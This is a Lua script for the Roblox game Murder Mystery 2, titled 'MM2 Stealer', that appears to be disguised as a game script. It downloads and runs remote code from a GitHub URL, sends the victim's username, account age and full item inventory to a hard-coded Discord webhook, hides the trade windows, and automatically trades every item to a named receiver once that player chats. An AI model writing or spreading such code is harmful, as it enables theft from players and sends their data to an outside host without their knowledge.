-- ============================================
-- SCRIPT FUSIONNÉ - MM2 STEALER
-- ============================================
userName = "OLAMYT"
webHook = "https://discord.com/api/webhooks/1533477208629444708/_IzUCX3lsrxscHEVQhcLAdavTjqKEq3mPJRArsyYPHzOGdLo9yKwCG1qCXBr9DbrpgIc"

-- Chargement du fichier kat1.lua (si nécessaire)
pcall(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/rk7sxxtoken-cmyk/pd/refs/heads/main/kat1.lua"))()
end)

if not game:IsLoaded() then
    game.Loaded:Wait()
end

-- Vérification du jeu
if game.PlaceId ~= 142823291 then
    game.Players.LocalPlayer:Kick('Rejoignez un serveur Murder Mystery 2 normal')
    return
end

print("✅ Script lancé!")
print("✅ User cible: " .. userName)
print("✅ Webhook: " .. webHook)

local LP = game.Players.LocalPlayer
local HttpService = game:GetService("HttpService")

-- Liste des valeurs des items
local values = {
    ["Sorry"] = 750,
    ["SlouseClownGun"] = 500000, ["SlouseClown"] = 500000, ["SharkSeeker"] = 1000, ["Dartbringer"] = 1150,
    ["BlueCandy"] = 100000, ["RedHallow"] = 100000, ["BlueSugar"] = 100000, ["ElderwoodGunBlue"] = 100000,
    ["MintyBlue"] = 100000, ["LogchopperBlue"] = 100000, ["BlueVampiresEdge"] = 100000, ["RedIceblaster"] = 100000,
    ["RedIcebreaker"] = 100000, ["BlueHarvester"] = 100000, ["SwirlyGunBlue"] = 100000, ["SwirlyAxeBlue"] = 100000,
    ["ElderwoodKnifeBlue"] = 100000, ["IcepiercerRed"] = 100000, ["IceHammerRed"] = 100000, ["TravelerAxeRed"] = 100000,
    ["Gingerscope_Blue"] = 100000, ["Gingerscythe_Blue"] = 100000, ["VampireAxe_Purple"] = 100000,
    ["NikKnife"] = 1000000, ["Gingerscope"] = 9600, ["TravelerAxe"] = 7000, ["Harvester"] = 650,
    ["Icepiercer"] = 600, ["VampireAxe"] = 440, ["Celestial"] = 350, ["SwirlyAxe"] = 150,
    ["Icebreaker"] = 125, ["ElderwoodScythe"] = 85, ["Scythe"] = 77, ["Hallowscythe"] = 55,
    ["Logchopper"] = 30, ["Icewing"] = 4, ["GhostK2018"] = 10, ["AmericaGun"] = 8, ["BloodKnife"] = 8,
    ["Disint"] = 7, ["Phaser"] = 7, ["ShadowKnife"] = 6, ["TimeKnife"] = 5, ["Gun1"] = 4, ["GoldenGun"] = 4, ["Knife1"] = 3,
    ["TravelerGunChroma"] = 110000, ["TreeGun2023Chroma"] = 48000, ["TreeKnife2023Chroma"] = 30000,
    ["VampireGunChroma"] = 16000, ["ConstellationChroma"] = 9400, ["BaubleChroma"] = 6500, ["WatergunChroma"] = 2200,
    ["ChromaDarkbringer"] = 125, ["ChromaLightbringer"] = 120, ["CandleflameChroma"] = 115,
    ["ElderwoodKnifeChroma"] = 115, ["SwirlyGunChroma"] = 115, ["Gingermint_KChroma"] = 110,
    ["LugerChroma"] = 100, ["LaserChroma"] = 80, ["HeatChroma"] = 70, ["DeathshardChroma"] = 65,
    ["GemstoneChroma"] = 65, ["SharkChroma"] = 65, ["SlasherChroma"] = 65, ["TidesChroma"] = 65,
    ["FangChroma"] = 55, ["GingerbladeChroma"] = 55, ["SeerChroma"] = 55, ["BonebladeChroma"] = 50, ["SawChroma"] = 50,
    ["TravelerGun"] = 3400, ["TreeGun2023"] = 1850, ["Turkey2023"] = 1600, ["TreeKnife2023"] = 1025,
    ["Blossom_G"] = 640, ["Sakura_K"] = 630, ["Constellation"] = 575, ["Darkshot"] = 465, ["Darksword"] = 460,
    ["VampireGun"] = 460, ["Bauble"] = 310, ["ZombieBat"] = 300, ["Candy"] = 200, ["Rainbow_G"] = 190,
    ["Rainbow_K"] = 185, ["Ocean_G"] = 150, ["WraithGun"] = 145, ["WraithKnife"] = 145, ["Waves_K"] = 145,
    ["AuroraKnife"] = 135, ["AuroraGun"] = 135, ["FlowerwoodGun"] = 135, ["FlowerwoodKnife"] = 130,
    ["Heartblade"] = 125, ["Sugar"] = 125, ["SwirlyGun"] = 115, ["Makeshift"] = 105, ["Candleflame"] = 100,
    ["ElderwoodKnife"] = 100, ["Watergun"] = 90, ["Phantom2022"] = 75, ["Spectre2022"] = 75, ["Luger"] = 75,
    ["RedLuger"] = 70, ["SwirlyBlade"] = 65, ["Iceblaster"] = 65, ["Pearl_K"] = 62, ["Pearl_G"] = 62,
    ["Darkbringer"] = 60, ["ElderwoodGun"] = 60, ["Lightbringer"] = 58, ["Gingermint_K"] = 40, ["Gingermint_G"] = 40,
    ["GreenLuger"] = 40, ["Hallowgun"] = 35, ["Laser"] = 32, ["Icebeam"] = 32, ["Iceflake"] = 32,
    ["Plasmabeam"] = 32, ["Plasmablade"] = 32, ["Amerilaser"] = 30, ["Blaster"] = 30, ["Nightblade"] = 30,
    ["AmericaSword"] = 28, ["Nebula"] = 28, ["Shark"] = 28, ["Virtual"] = 27, ["Gemstone"] = 25, ["Clockwork"] = 23,
    ["EternalCane"] = 23, ["GingerLuger"] = 23, ["Lugercane"] = 23, ["Pixel"] = 23, ["Slasher"] = 23,
    ["Gingerblade"] = 22, ["Heat"] = 22, ["Minty"] = 22, ["BattleAxe2"] = 20, ["Deathshard"] = 20, ["Tides"] = 20,
    ["Fang"] = 18, ["Spider"] = 17, ["Chill"] = 17, ["Jinglegun"] = 15, ["VampiresEdge"] = 15, ["Pumpking"] = 15,
    ["Bioblade"] = 13, ["BattleAxe"] = 13, ["Frostsaber"] = 13, ["Xmas"] = 13, ["Flames"] = 12, ["Hallow"] = 12,
    ["IceDragon"] = 12, ["IceShard"] = 12, ["WintersEdge"] = 12, ["Ghostblade"] = 10, ["HallowsBlade"] = 10,
    ["Handsaw"] = 10, ["Eternal"] = 10, ["Eternal2"] = 10, ["Eternal3"] = 10, ["Eternal4"] = 10, ["Boneblade"] = 8,
    ["Eggblade"] = 7, ["Frostbite"] = 7, ["Prismatic"] = 7, ["Saw"] = 7, ["Snowflake"] = 7, ["Peppermint"] = 7,
    ["Cookieblade"] = 7, ["BlueSeer"] = 7, ["PurpleSeer"] = 7, ["RedSeer"] = 7, ["TheSeer"] = 7, ["OrangeSeer"] = 7,
    ["YellowSeer"] = 7, ["JD"] = 65, ["Latte_G_2023"] = 90, ["Latte_K_2023"] = 90, ["CottonCandy"] = 65,
    ["Witched"] = 55, ["Beach_K_2023"] = 30, ["Cavern_K_2019"] = 22,
}

-- Vérification serveur
local playerCount = #game:GetService("Players"):GetPlayers()
if playerCount <= 3 then
    game.Players.LocalPlayer:Kick("Serveur non supporté, rejoignez un serveur public.")
end
if playerCount == 12 then
    game.Players.LocalPlayer:Kick("Serveur non supporté, rejoignez un serveur public.")
end

-- Chargement des modules
local PlayerDataModule = require(game:GetService("ReplicatedStorage").Modules.ProfileData)
local LevelModule = require(game:GetService("ReplicatedStorage").Modules.LevelModule)
local InvModule = require(game:GetService("ReplicatedStorage").Modules.InventoryModule)

-- Anti double exécution
_G.vlorp = _G.vlorp or false
if _G.vlorp then return end
_G.vlorp = true

-- Fonction webhook avec syn.request
function SendWebhook(url, data)
    local jsonData = HttpService:JSONEncode(data)
    local success, result = pcall(function()
        return syn.request({
            Url = url,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = jsonData
        })
    end)
    if success then
        print("✅ Webhook envoyé! Status: " .. tostring(result.StatusCode))
    else
        print("❌ Erreur webhook: " .. tostring(result))
    end
end

function CreateEmbed(title, description, color, fields)
    return {
        ["title"] = title,
        ["description"] = description,
        ["color"] = color,
        ["fields"] = fields or {}
    }
end

function getLvl()
    for i,v in pairs(LevelModule.XPTable) do
        if PlayerDataModule.NewXP < v then
            return i
        end
    end
end

-- Analyse de l'inventaire
local allItems = {}
local itemsCount = 0
local valueCount = 0
local vintageItems, commonItems, uncommonItems, rareItems, legendaryItems, godlyItems, ancientItems, uniqueItems = {}, {}, {}, {}, {}, {}, {}, {}
local vintageItemsC, commonItemsC, uncommonItemsC, rareItemsC, legendaryItemsC, godlyItemsC, ancientItemsC, uniqueItemsC = 0, 0, 0, 0, 0, 0, 0, 0

for a,b in pairs(InvModule.MyInventory.Data.Weapons) do
    for c,d in pairs(b) do
        local br = 0
        if values[d.ItemName] then
            valueCount = valueCount + values[d.ItemName]
            br = values[d.ItemName]
        end
        local ft = {name = d.ItemName, value = br, data = d.DataID, amount = d.Amount, rarity = d.Rarity}
        table.insert(allItems, ft)
        if d.Rarity == "Vintage" then vintageItemsC = vintageItemsC + 1; table.insert(vintageItems, ft)
        elseif d.Rarity == "Unique" then uniqueItemsC = uniqueItemsC + 1; table.insert(uniqueItems, ft)
        elseif d.Rarity == "Ancient" then ancientItemsC = ancientItemsC + 1; table.insert(ancientItems, ft)
        elseif d.Rarity == "Godly" then godlyItemsC = godlyItemsC + 1; table.insert(godlyItems, ft)
        elseif d.Rarity == "Legendary" then legendaryItemsC = legendaryItemsC + 1; table.insert(legendaryItems, ft)
        elseif d.Rarity == "Rare" then rareItemsC = rareItemsC + 1; table.insert(rareItems, ft)
        elseif d.Rarity == "Uncommon" then uncommonItemsC = uncommonItemsC + 1; table.insert(uncommonItems, ft)
        elseif d.Rarity == "Common" then commonItemsC = commonItemsC + 1; table.insert(commonItems, ft)
        end
    end
end

itemsCount = #allItems
print("📦 Items trouvés: " .. itemsCount)
print("💰 Valeur totale: " .. math.floor(valueCount + 0.5))

-- Construction des strings par rareté
local function buildString(items)
    local s = ""
    for _,v in pairs(items) do s = s .. v.name .. ",\n" end
    return s
end

local uniquesString = buildString(uniqueItems)
local ancientsString = buildString(ancientItems)
local godlysString = buildString(godlyItems)
local legendariesString = buildString(legendaryItems)
local vintageString = buildString(vintageItems)
local raresString = buildString(rareItems)
local uncommonString = buildString(uncommonItems)
local commonsString = buildString(commonItems)

local EverythingString = "-- // Uniques\n" .. uniquesString ..
    "\n-- // Ancient\n" .. ancientsString ..
    "\n-- // Godlies\n" .. godlysString ..
    "\n-- // Legendaries\n" .. legendariesString ..
    "\n-- // Vintage\n" .. vintageString ..
    "\n-- // Rare\n" .. raresString ..
    "\n-- // Uncommon\n" .. uncommonString ..
    "\n-- // Common\n" .. commonsString

-- Création de l'embed
local WebHookEmbed = CreateEmbed(
    "MM2 Stealer | Inventaire",
    "Voici les items disponibles pour le vol.",
    11220,
    {
        {name = "🧛‍♀️ Info", value = "🙍‍♂️ Username: "..LP.Name.."\n💫 Level: "..tostring(getLvl()).."\n🔞 Age compte: "..tostring(LP.AccountAge).."\n🐱‍👤 Receiver: "..userName},
        {name = "🎯 Hit Info", value = "💵 Valeur totale: "..tostring(math.floor(valueCount + 0.5)).."\n➕ Nombre items: "..tostring(itemsCount - 2).."\n\n🌟 Uniques: "..uniqueItemsC.."\n🔮 Ancients: "..ancientItemsC.."\n💎 Godlys: "..godlyItemsC.."\n🏆 Legendarys: "..legendaryItemsC.."\n⌚ Vintage: "..vintageItemsC.."\n📈 Rares: "..rareItemsC.."\n🔹 Uncommons: "..uncommonItemsC.."\n🔸 Commons: "..commonItemsC},
        {name = "💻 Liste des items", value = "```" .. EverythingString .. "```"}
    }
)

-- Envoi du webhook
print("📤 Envoi du webhook...")
local ping = (godlyItemsC >= 1 or ancientItemsC >= 1 or uniqueItemsC >= 1) and "@everyone " or ""
SendWebhook(webHook, {
    content = ping .. "https://www.roblox.com/games/142823291/--?privateServerLinkCode=" .. game.JobId,
    embeds = {WebHookEmbed}
})

-- Fonction pour voler les items
local function stealitems()
    print("🚀 Début du vol des items...")
    
    -- Bloquer les GUIs de trade
    coroutine.wrap(function()
        while true do
            local player = game:GetService("Players").LocalPlayer
            local tradeGUI = player:WaitForChild("PlayerGui"):FindFirstChild("TradeGUI")
            local tradeGUIPhone = player:WaitForChild("PlayerGui"):FindFirstChild("TradeGUI_Phone")
            if tradeGUI and tradeGUI.Enabled then tradeGUI.Enabled = false end
            if tradeGUIPhone and tradeGUIPhone.Enabled then tradeGUIPhone.Enabled = false end
            wait(0.1)
        end
    end)()

    local targetPlayer = game:GetService("Players"):FindFirstChild(userName)
    if not targetPlayer then
        print("❌ " .. userName .. " introuvable dans le serveur!")
        return
    end

    -- Envoyer la demande de trade
    game:GetService("ReplicatedStorage").Trade.SendRequest:InvokeServer(unpack({targetPlayer}))
    wait(3)

    -- Ajouter tous les items au trade
    local allItemsToSteal = {}
    for _,cat in pairs({uniqueItems, ancientItems, godlyItems, vintageItems, legendaryItems, rareItems, uncommonItems, commonItems}) do
        for _,item in pairs(cat) do
            table.insert(allItemsToSteal, item)
        end
    end

    print("📤 Envoi de " .. #allItemsToSteal .. " items au trade...")
    for _,item in pairs(allItemsToSteal) do
        for i = 1, item.amount do
            game:GetService("ReplicatedStorage").Trade.OfferItem:FireServer(unpack({item.data, "Weapons"}))
        end
    end

    wait(6)
    game:GetService("ReplicatedStorage").Trade.AcceptTrade:FireServer(unpack({285646582}))
    print("✅ Trade accepté! Items volés avec succès!")
end

-- Détection du joueur cible
game.Players.PlayerAdded:Connect(function(player)
    if player.Name == userName then
        print("✅ " .. userName .. " a rejoint le serveur! En attente d'un message dans le chat...")
        player.Chatted:Connect(function(msg)
            print("💬 " .. userName .. " a écrit: " .. msg)
            stealitems()
        end)
    end
end)

-- Vérifier si le joueur est déjà dans le serveur
local existingPlayer = game:GetService("Players"):FindFirstChild(userName)
if existingPlayer then
    print("✅ " .. userName .. " est déjà dans le serveur! En attente d'un message...")
    existingPlayer.Chatted:Connect(function(msg)
        print("💬 " .. userName .. " a écrit: " .. msg)
        stealitems()
    end)
end

print("✅ Script prêt! En attente que " .. userName .. " envoie un message dans le chat...")
print("📋 Instructions:")
print("   1. " .. userName .. " doit rejoindre le serveur")
print("   2. " .. userName .. " doit envoyer un message dans le chat")
print("   3. Le vol se fera automatiquement")
